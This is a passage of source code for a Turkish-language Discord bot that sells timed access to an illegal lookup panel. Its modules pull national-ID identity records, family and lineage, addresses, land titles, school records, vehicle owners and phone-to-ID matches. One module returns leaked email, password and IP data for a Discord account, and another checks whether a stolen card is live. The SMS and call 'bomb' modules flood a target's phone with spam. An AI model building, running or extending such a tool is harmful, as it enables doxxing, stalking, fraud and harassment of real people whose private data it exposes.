  tc: { ad: 'TC', inputs: tcGirdi, calis: (v) => tcSorgu(v.tc), yaz: (d) => `TC Sorgu\nTC: ${d.tc} (${d.checksum}${d.nvi ? ' / NVI: ' + d.nvi : ''})\n` + blok('Kimlik', [['Ad', d.ad], ['Soyad', d.soyad], ['Dogum', d.dogum || d.yil], ['Cinsiyet', d.cinsiyet], ['Medeni', d.medeni], ['Din', d.din], ['Kan', d.kan], ['Il', d.il], ['Ilce', d.ilce], ['Vergi no', d.vergi]]) + '\n' + (Object.keys(d.ham || {}).length ? 'Ham kayit:\n' + duz(d.ham, 2) : '') },
  ippro: { ad: 'IP Pro', inputs: [{ id: 'ip', label: 'IP Adresi', ph: '85.34.12.9' }], calis: (v) => ipSorgu(v.ip), yaz: (d) => 'IP Sorgu Pro\n' + duz(d) },
  tcgms: { ad: 'TC - GSM', inputs: tcGirdi, calis: (v) => tcGsm(v.tc), yaz: (d) => `TC - GSM\nTC: ${d.tc}\nBulunan numara: ${d.adet}\n\n` + d.numaralar.map((x, i) => `${i + 1}. ${typeof x === 'string' ? x : duz(x)}`).join('\n') },
  gsmtc: { ad: 'GSM - TC', inputs: [{ id: 'gsm', label: 'Telefon', ph: '05XX XXX XX XX' }], calis: (v) => gsmTc(v.gsm), yaz: (d) => `GSM - TC\nGSM: ${d.gsm}\nBulunan: ${d.adet}\n\n` + d.kayitlar.map((x, i) => `[${i + 1}]\n${duz(x, 2)}`).join('\n\n') },
  aile: { ad: 'Aile Pro', inputs: tcGirdi, calis: (v) => ailePro(v.tc), yaz: (d) => `Aile Pro\nTC: ${d.tc}\nKayit: ${d.kayitlar.length}\n\n` + d.kayitlar.map((x, i) => `[${i + 1}]\n${duz(x, 2)}`).join('\n\n') },
  adres: { ad: 'Adres', inputs: tcGirdi, calis: (v) => adresSorgu(v.tc), yaz: (d) => `Adres Sorgu\nTC: ${d.tc}\nBulunan: ${d.adet}\n\n` + d.adresler.map((x, i) => `[${i + 1}]\n${duz(x, 2)}`).join('\n\n') },
  sulale: { ad: 'Sulale', inputs: tcGirdi, calis: (v) => sulaleSorgu(v.tc), yaz: (d) => `Sulale Sorgu\nTC: ${d.tc}\nKayit: ${d.kayitlar.length}\n\n` + d.kayitlar.map((x, i) => `[${i + 1}]\n${duz(x, 2)}`).join('\n\n') },
  eokul: { ad: 'E-Okul', inputs: tcGirdi, calis: (v) => eokulSorgu(v.tc), yaz: (d) => `E-Okul Sorgu\nTC: ${d.tc}\nKayit: ${d.kayitlar.length}\n\n` + d.kayitlar.map((x, i) => `[${i + 1}]\n` + blok('Ogrenci', [['Ad', x.ad], ['Soyad', x.soyad], ['Okul', x.okul], ['Sinif', x.sinif], ['Sube', x.sube], ['Numara', x.numara], ['Donem', x.donem], ['Durum', x.durum]]) + (x.ham ? duz(x.ham, 2) : '')).join('\n\n') },
  tapu: { ad: 'Tapu', inputs: tcGirdi, calis: (v) => tapuSorgu(v.tc), yaz: (d) => `Tapu Sorgu\nTC: ${d.tc}\nKayit: ${d.tapular.length}\n\n` + d.tapular.map((x, i) => `[${i + 1}]\n${duz(x, 2)}`).join('\n\n') },
  plaka: { ad: 'Plaka sorgu', inputs: [{ id: 'plaka', label: 'Plaka', ph: '34 ABC 123' }], calis: (v) => plakaSorgu(v.plaka), yaz: (d) => `Plaka Sorgu\nPlaka: ${d.plaka}\nIl: ${d.il}\n\n` + blok('ARAC SAHIBI', [['Ad soyad', d.sahip], ['TC', d.tc]]) + '\nTum kayit:\n' + d.kayitlar.map((x, i) => `[${i + 1}]\n${duz(x, 2)}`).join('\n\n') },
  discordid: {
    ad: 'Discord ID',
    inputs: [{ id: 'id', label: 'Discord ID', ph: '123456789012345678', min: 17, max: 20 }],
    calis: (v) => discordId(v.id),
    yaz: (d) => `Discord ID Sorgu\n` + blok('Hesap', [['ID', d.id], ['Kullanici', d.ad || d.etiket], ['Gorunen ad', d.gorunenAd], ['Olusturma', d.olusturma ? tarih(d.olusturma) : null], ['Bot', d.bot ? 'evet' : null], ['Rozetler', (d.rozetler || []).join(', ') || null], ['Avatar', d.avatar], ['Banner', d.banner]]) + blok('E-posta', d.eposta.map((x) => ['Gmail', x])) + blok('Sifre', d.sifre.map((x) => ['Sifre', x])) + blok('IP', d.ipler.map((x) => ['IP', x])) + blok('Telefon', d.telefon.map((x) => ['GSM', x])) + (d.not ? '\nNot: ' + d.not + '\n' : '') + (d.eposta.length || d.ipler.length ? '' : '\nVeri tabaninda kayit yok.\n')
  },
  sitelog: { ad: 'Site Log', inputs: [{ id: 'site', label: 'Domain', ph: 'ornek.com' }], calis: (v) => siteLog(v.site), yaz: (d) => `Site Log\nDomain: ${d.domain}\n` + (d.hesaplar ? '\nHesaplar:\n' + duz(d.hesaplar, 2) : '') + (d.rdap ? '\nRDAP:\n' + duz(d.rdap, 2) : '') + (d.whois ? '\nWHOIS:\n' + d.whois : '') },
  iban: { ad: 'IBAN sorgu', inputs: [{ id: 'iban', label: 'IBAN', ph: 'TR00 0000 0000 0000 0000 0000 00' }], calis: (v) => ibanSorgu(v.iban), yaz: (d) => `IBAN Sorgu\nIBAN: ${d.iban}\nChecksum: ${d.checksum}\n` + blok('Banka', [['Banka', d.banka], ['Sahip', d.sahip], ['Sube', d.sube], ['Hesap', d.hesap]]) },
  cccheck: { ad: 'CC Check', inputs: [{ id: 'cc', label: 'Kart No', ph: '4355 0000 0000 0000' }], calis: (v) => ccCheck(v.cc), yaz: (d) => `CC Check\nKart: ${d.kart}\nLuhn: ${d.luhn}\nSema: ${d.sema}\n` + blok('BIN', [['Banka', d.banka], ['Ulke', d.ulke], ['Tip', d.tip]]) + `\nDurum: ${d.durum || '-'}\nMesaj: ${d.mesaj}` },
  ipsorgu: { ad: 'IP Sorgu', inputs: [{ id: 'ip', label: 'IP Adresi', ph: '85.34.12.9' }], calis: (v) => ipSorgu(v.ip), yaz: (d) => 'IP Sorgu\n' + duz(d) },
  smsbomb: { ad: 'SMS Bomb', inputs: [{ id: 'gsm', label: 'Telefon', ph: '05XX XXX XX XX' }, { id: 'adet', label: 'Adet', ph: '10' }], calis: (v) => bomba(UCLAR.sms, v.gsm, adetAl(v, 10)), yaz: (d) => 'SMS Bomb\n' + duz(d) },
  callbomb: { ad: 'Call Bomb', inputs: [{ id: 'gsm', label: 'Telefon', ph: '05XX XXX XX XX' }, { id: 'adet', label: 'Adet', ph: '5' }], calis: (v) => bomba(UCLAR.call, v.gsm, adetAl(v, 5)), yaz: (d) => 'Call Bomb\n' + duz(d) },
  smscall: { ad: 'SMS + Call', inputs: [{ id: 'gsm', label: 'Telefon', ph: '05XX XXX XX XX' }, { id: 'adet', label: 'Adet', ph: '5' }], calis: async (v) => { const a = adetAl(v, 5); const [s, c] = await Promise.allSettled([bomba(UCLAR.sms, v.gsm, a), bomba(UCLAR.call, v.gsm, a)]); return { sms: s.value || { hata: s.reason.message }, call: c.value || { hata: c.reason.message } }; }, yaz: (d) => 'SMS + Call\n\nSMS:\n' + duz(d.sms, 2) + '\n\nCALL:\n' + duz(d.call, 2) }
};

const SIRA = ['adsoyad', 'adsoyadililce', 'tc', 'ippro', 'tcgms', 'gsmtc', 'aile', 'adres', 'sulale', 'eokul', 'tapu', 'plaka', 'discordid', 'sitelog', 'iban', 'cccheck', 'ipsorgu', 'smsbomb', 'callbomb', 'smscall'];

const MENU = [
  'Ad soyad — Ad ve soyad\'a göre sorgular.',
  'Ad soyad il ilçe — Ad soyad il ilçe\'ye göre sorgular.',
  'TC — TC\'yi sorgular.',
  'IP Pro — Detaylı IP adresi sorgular.',
  'TC - GSM — TC\'ye göre GSM iletir.',
  'GSM - TC — GSM\'ye göre TC iletir.',
  'Aile Pro — TC\'ye göre detaylı sorgular.',
  'Adres — TC\'ye göre adres bulur.',
  'Sülale — TC\'ye göre sülale bulur.',
  'E-Okul — TC\'ye göre E-Okul sorgular.',
  'Tapu — TC\'ye göre Tapuları bulur.',
  'Plaka sorgu — Plakaya göre sahibini, TC\'sini ve tüm araç bilgilerini verir.',
  'Dıscord ID — ID\'ye ait Gmail, şifre ve IP datalarını verir.',
  'Site Log — Sitenin loglarını iletir.',
  'IBAN sorgu — IBAN\'I sorgular.',
  'CC Check — CC\'yi test eder live - offline.',
  'IP Sorgu — Standart IP sorgu.',
  'SMS Bomb — Yazılan numaraya yazılan adet kadar SMS spam atar.',
  'Call Bomb — Yazılan numaraya yazılan adet kadar Call spam atar.',
  'SMS + Call — Yazılan numaraya SMS ve Call spamını birlikte atar.'
].join('\n');

const ALT = 'Bu özellikleri kullanmak için 35 dakikalık süreli izin alabilirsiniz. Boost basarak sınırsız izin alabilirsiniz ( boostu çekerseniz iptal olur )\n\n.gg/sarachane';

/* ================= ISTEMCI ================= */
const client = new Client({
  intents: [GatewayIntentBits.Guilds, GatewayIntentBits.GuildMessages, GatewayIntentBits.MessageContent, GatewayIntentBits.DirectMessages, GatewayIntentBits.GuildMembers],
  partials: [Partials.Channel, Partials.Message]
});

client.on('error', (e) => console.error('[client.error]', e.message));
client.on('warn', (w) => console.warn('[client.warn]', w));

/* ================= LOG ================= */
async function logla(kullanici, eylem) {
  try {
    const kanal = client.channels.cache.get(cfg.logKanal) || await client.channels.fetch(cfg.logKanal).catch(() => null);
    if (!kanal) return;
    await kanal.send({
      embeds: [new EmbedBuilder().setColor(0x2b2d31)
        .setAuthor({ name: kullanici.tag || kullanici.user?.tag || 'bilinmiyor', iconURL: kullanici.displayAvatarURL ? kullanici.displayAvatarURL() : undefined })
        .setDescription(`**${eylem}**`)
        .setFooter({ text: kullanici.id || kullanici.user?.id || '' })
        .setTimestamp()]
    });
  } catch (e) { console.error('[log]', e.message); }
}

client.on('guildCreate', async (g) => {
  if (cfg.guildId && g.id !== cfg.guildId) {
    await g.leave().catch(() => null);
    console.log('[guild] ayrildi:', g.name);
  }
});

/* ---- komutlar ---- */
const bekleme = new Map();

client.on('messageCreate', async (m) => {
  try {
    if (m.author.bot) return;
    if (cfg.guildId && (!m.guild || m.guild.id !== cfg.guildId)) return;
    const icerik = m.content.trim();
    if (!icerik.toLowerCase().startsWith(cfg.prefix.toLowerCase())) return;
    const [komut, ...arg] = icerik.slice(cfg.prefix.length).split(/\s+/);
    const k = komut.toLowerCase();

    if (k === 'kur') {
      if (!yetkiliVar(m, cfg.rolYetkili)) return m.reply('Bu komut icin yetkin yok.');
      const e = erisim(m.author.id, m.member);
      const embed = new EmbedBuilder().setColor(0x5865f2)
        .setAuthor({ name: 'Saraçhane Sorgu Paneli' })
        .setTitle('🛰️ Menü')
        .setDescription(MENU)
        .addFields({ name: '\u200b', value: ALT })
        .setFooter({ text: e ? `Iznin: ${sinirsizMi(e) ? 'sınırsız' : kalanMetin(e) + ' kaldı'}` : 'Iznin yok — butonlar calismaz' });
      const satirlar = [];
      for (let i = 0; i < SIRA.length; i += 5) {
        const r = new ActionRowBuilder();
        for (const key of SIRA.slice(i, i + 5)) {
          const b = new ButtonBuilder().setCustomId('kur:' + key).setLabel(MODUL[key].ad.slice(0, 80))
            .setStyle(key.includes('bomb') || key === 'smscall' ? ButtonStyle.Success : ButtonStyle.Secondary);
          if (!e) b.setDisabled(true);
          r.addComponents(b);
        }
        satirlar.push(r);
      }
      logla(m.author, 'Menüyü açtı');
      return m.reply({ embeds: [embed], components: satirlar });
    }

    if (k === 'yardim' || k === 'yardım') {
      if (!yetkiliVar(m, cfg.rolYetkili)) return m.reply('Bu komut icin yetkin yok.');
      const metin = SIRA.map((key, i) => `${i + 1}. ${MODUL[key].ad}\n   ${MENU.split('\n')[i].split('— ')[1]}\n   Girdi: ${MODUL[key].inputs.map((x) => x.label).join(', ')}`).join('\n\n');
      return m.reply({ content: '**Yardim**\n\n' + metin.slice(0, 1900) + '\n\n' + ALT });
    }

    if (k === '35izin') {
      if (!yetkiliVar(m, cfg.rolIzin) && !yetkiliVar(m, cfg.rolYetkili)) return m.reply('Bu komut icin yetkin yok.');
      const kod = yeniKod();
      DB.kodlar[kod] = { tip: 'sureli', dk: cfg.izinDk, olusturan: m.author.id, kisi: null, bitis: null, ts: Date.now() };
      kaydet();
      logla(m.author, 'Süreli izin kodu üretti');
      return m.reply({ embeds: [new EmbedBuilder().setColor(0x57f287).setTitle('✅ Süreli izin kodu').setDescription(`Kod: \`${kod}\`\nSüre: **${cfg.izinDk} dakika**\nTek kişilik — \`${cfg.prefix}aktifleştir ${kod}\``).setFooter({ text: 'Wudi' })] });
    }

    if (k === 'sınırsızizin' || k === 'sinirsizizin') {
      if (!yetkiliVar(m, cfg.rolIzin) && !yetkiliVar(m, cfg.rolYetkili)) return m.reply('Bu komut icin yetkin yok.');
      const kod = yeniKod();
      DB.kodlar[kod] = { tip: 'sinirsiz', dk: 0, olusturan: m.author.id, kisi: null, bitis: null, ts: Date.now() };
      kaydet();
      logla(m.author, 'Sınırsız izin kodu üretti');
      return m.reply({ embeds: [new EmbedBuilder().setColor(0x57f287).setTitle('✅ Sınırsız izin kodu').setDescription(`Kod: \`${kod}\`\nSüre: **sınırsız**\nTek kişilik — \`${cfg.prefix}aktifleştir ${kod}\``).setFooter({ text: 'Wudi' })] });
    }

    if (k === 'aktifleştir' || k === 'aktiflestir') {
      const kod = (arg[0] || '').trim();
      if (!kod) return m.reply(`Kullanim: ${cfg.prefix}aktifleştir <kod>`);
      const kayit = DB.kodlar[kod];
      if (!kayit) return m.reply('Kod bulunamadi.');
      if (kayit.kisi && kayit.kisi !== m.author.id) return m.reply('Bu kod baskasina kilitli.');
      if (kayit.tip === 'sureli') {
        const e = DB.erisim[m.author.id];
        const bitis = Math.max(Date.now(), e && e.bitis ? e.bitis : 0) + kayit.dk * 60000;
        DB.erisim[m.author.id] = { tip: 'sureli', bitis, kod };
      } else {
        DB.erisim[m.author.id] = { tip: 'sinirsiz', bitis: null, kod };
      }
      kayit.kisi = m.author.id;
      kayit.bitis = DB.erisim[m.author.id].bitis;
      kaydet();
      bekleme.delete(m.author.id);
      logla(m.author, 'İzin aktifleştirdi');
      return m.reply({ embeds: [new EmbedBuilder().setColor(0x57f287).setTitle('✅ İzin aktif').setDescription(kayit.tip === 'sureli' ? `Kalan süre: **${kalanMetin(DB.erisim[m.author.id])}**\nSorgu başına 1 dakika bekleme var.` : 'Sınırsız izin aktif, bekleme yok.').setFooter({ text: 'Wudi' })] });
    }

    if (k === 'izinsil') {
      if (!yetkiliVar(m, cfg.rolIzin) && !yetkiliVar(m, cfg.rolYetkili)) return m.reply('Bu komut icin yetkin yok.');
      const kod = (arg[0] || '').trim();
      const kayit = DB.kodlar[kod];
      if (!kayit) return m.reply('Kod bulunamadi.');
      if (kayit.kisi) delete DB.erisim[kayit.kisi];
      delete DB.kodlar[kod];
      kaydet();
      logla(m.author, 'İzin sildi');
      return m.reply(`🗑️ \`${kod}\` silindi${kayit.kisi ? ' ve sahibinin izni kapatildi' : ''}.`);
    }
  } catch (e) {
    console.error('[mesaj]', e);
  }
});

/* ---- buton / modal ---- */
client.on('interactionCreate', async (i) => {
  try {
    if (i.isButton() && i.customId.startsWith('kur:')) {
      const e = erisim(i.user.id, i.member);
      if (!e) return i.reply({ content: 'Iznin bitti.', flags: MessageFlags.Ephemeral });
      const key = i.customId.split(':')[1];
      const mod = MODUL[key];
      if (!mod) return i.reply({ content: 'Bilinmeyen modul.', flags: MessageFlags.Ephemeral });
      logla(i.user, `${mod.ad} butonuna tıkladı`);
      const modal = new ModalBuilder().setCustomId('modal:' + key).setTitle(mod.ad.slice(0, 45));
      for (const g of mod.inputs.slice(0, 5)) {
        const t = new TextInputBuilder().setCustomId(g.id).setLabel(g.label.slice(0, 45)).setStyle(TextInputStyle.Short).setRequired(g.required !== false);
        if (g.ph) t.setPlaceholder(g.ph.slice(0, 100));
        if (g.min) t.setMinLength(g.min);
        if (g.max) t.setMaxLength(g.max);
        modal.addComponents(new ActionRowBuilder().addComponents(t));
      }
      return i.showModal(modal);
    }

    if (i.isModalSubmit() && i.customId.startsWith('modal:')) {
      const e = erisim(i.user.id, i.member);
      if (!e) return i.reply({ content: 'Iznin bitti.', flags: MessageFlags.Ephemeral });
      const key = i.customId.split(':')[1];
      const mod = MODUL[key];
      if (!mod) return;

      if (!sinirsizMi(e)) {
        const simdi = Date.now();
        const son = bekleme.get(i.user.id) || 0;
        if (simdi - son < cfg.cooldownMs) return i.reply({ content: `⏳ Sorgu başına 1 dakika bekleme var. Kalan: ${Math.ceil((cfg.cooldownMs - (simdi - son)) / 1000)} sn`, flags: MessageFlags.Ephemeral });
        bekleme.set(i.user.id, simdi);
      }

      await i.deferReply({ flags: MessageFlags.Ephemeral });

      const v = {};
      for (const g of mod.inputs) { try { v[g.id] = i.fields.getTextInputValue(g.id).trim(); } catch { v[g.id] = ''; } }

      let veri;
      try { veri = await mod.calis(v); }
      catch (err) {
        if (!sinirsizMi(e)) bekleme.delete(i.user.id);
        logla(i.user, `${mod.ad} sorgusu hata verdi`);
        return i.editReply({ content: `❌ **${mod.ad}**: ${err.message}` });
      }

      const metin = mod.yaz(veri);
      logla(i.user, `${mod.ad} sorgusu yaptı`);
      try {
        await teslim(i.user, mod.ad, metin);
        return i.editReply({ content: `✅ **${mod.ad}** sonucu DM'ine gonderildi.` });
      } catch {
        return i.editReply({ content: `⚠️ DM kapali. Sonuc:\n\`\`\`\n${metin.slice(0, 1700)}\n\`\`\`` });
      }
    }
  } catch (e) {
    console.error('[interaction]', e);
    try {
      const y = { content: 'Hata olustu.', flags: MessageFlags.Ephemeral };
      if (i.deferred || i.replied) await i.followUp(y); else await i.reply(y);
    } catch {}
  }
});

client.once('ready', () => console.log(`[bot] ${client.user.tag} hazir — ${UCLAR.sms.length} sms / ${UCLAR.call.length} call uc, ${Object.keys(DCVERI).length} dc veri, ${Object.keys(SITELER).length} site`));

client.login(cfg.token);